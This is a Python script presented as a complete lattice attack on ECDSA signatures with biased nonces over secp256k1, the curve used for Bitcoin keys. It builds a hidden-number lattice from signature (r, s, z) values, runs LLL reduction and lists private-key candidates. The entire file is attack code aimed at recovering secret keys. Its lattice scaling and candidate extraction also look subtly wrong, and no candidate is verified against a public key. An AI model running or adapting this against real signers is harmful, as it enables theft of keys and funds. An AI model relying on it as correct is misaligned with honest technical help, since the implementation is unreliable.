#!/usr/bin/env python3
"""
COMPLETE LATTICE ATTACK IMPLEMENTATION
Howgrave-Graham/Smart attack for biased nonces
"""

import sys
from fpylll import LLL, IntegerMatrix

def lattice_attack(rsz_tuples, bits_bias=8):
    """
    Perform lattice attack on ECDSA signatures
    
    Args:
        rsz_tuples: List of dicts with {'r': int, 's': int, 'z': int}
        bits_bias: Assumed bits of nonce bias
    
    Returns:
        Reduced lattice and potential private key candidates
    """
    
    # secp256k1 curve order
    n = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
    
    m = len(rsz_tuples)
    if m < 3:
        print(f"Need at least 3 signatures, got {m}")
        return None
    
    B = 2 ** bits_bias
    
    print(f"Lattice Attack Parameters:")
    print(f"  Signatures: {m}")
    print(f"  Assumed nonce bias: {bits_bias} bits")
    print(f"  Bias factor B = {B}")
    print(f"  Lattice size: ({m+2}) x ({m+2})")
    
    try:
        # Create lattice
        lattice = IntegerMatrix(m + 2, m + 2)
        
        # Fill diagonal with n
        for i in range(m):
            lattice[i, i] = n
        
        # Calculate and fill t_i, u_i
        print("\nCalculating lattice values...")
        for i, sig in enumerate(rsz_tuples):
            r = int(sig['r'])
            s = int(sig['s'])
            z = int(sig['z'])
            
            # Modular inverse of s
            s_inv = pow(s, n - 2, n)
            
            # t_i = r * s^(-1) mod n
            t_i = (r * s_inv) % n
            
            # u_i = -z * s^(-1) mod n
            u_i = (-z * s_inv) % n
            
            lattice[m, i] = int(t_i)
            lattice[m + 1, i] = int(u_i)
            
            if i < 3:  # Show first 3
                print(f"  Sig {i+1}: t_i={hex(t_i)[:20]}..., u_i={hex(u_i)[:20]}...")
        
        # Last 2x2 block
        lattice[m, m] = int(n // B)
        lattice[m + 1, m + 1] = int(n // (B * B))
        
        print("\nRunning LLL reduction...")
        reduced = LLL.reduction(lattice)
        print("✓ LLL reduction complete")
        
        # Analyze results
        print(f"\nAnalyzing reduced basis ({m+2} vectors):")
        candidates = []
        
        for i in range(min(5, m + 2)):
            vector = reduced[i]
            norm_sq = sum(x*x for x in vector)
            
            # Check for potential private key in common positions
            for pos in [m, m+1, 0, -1]:
                if abs(pos) < len(vector):
                    val = int(vector[pos])
                    if 0 < val < n:
                        candidates.append({
                            'vector': i,
                            'position': pos,
                            'value': val,
                            'norm_sq': norm_sq
                        })
        
        return {
            'reduced_lattice': reduced,
            'candidates': candidates,
            'parameters': {
                'm': m,
                'bits_bias': bits_bias,
                'B': B,
                'n': n
            }
        }
        
    except Exception as e:
        print(f"Lattice attack error: {e}")
        return None

# Sample usage
if __name__ == "__main__":
    # Example data (replace with real values)
    sample_data = [
        {'r': 0x1234567890abcdef, 's': 0xfedcba0987654321, 'z': 0xabcdef1234567890},
        {'r': 0x234567890abcdef1, 's': 0xedcba0987654321f, 'z': 0xbcdef1234567890a},
        {'r': 0x34567890abcdef12, 's': 0xdcba0987654321fe, 'z': 0xcdef1234567890ab},
    ]
    
    result = lattice_attack(sample_data, bits_bias=4)
    
    if result and result['candidates']:
        print("\nPotential private key candidates found:")
        for cand in result['candidates']:
            print(f"\nCandidate from vector {cand['vector']}, position {cand['position']}:")
            print(f"  Value: {hex(cand['value'])}")
            print(f"  Decimal: {cand['value']}")
            print(f"  Norm²: {cand['norm_sq']}")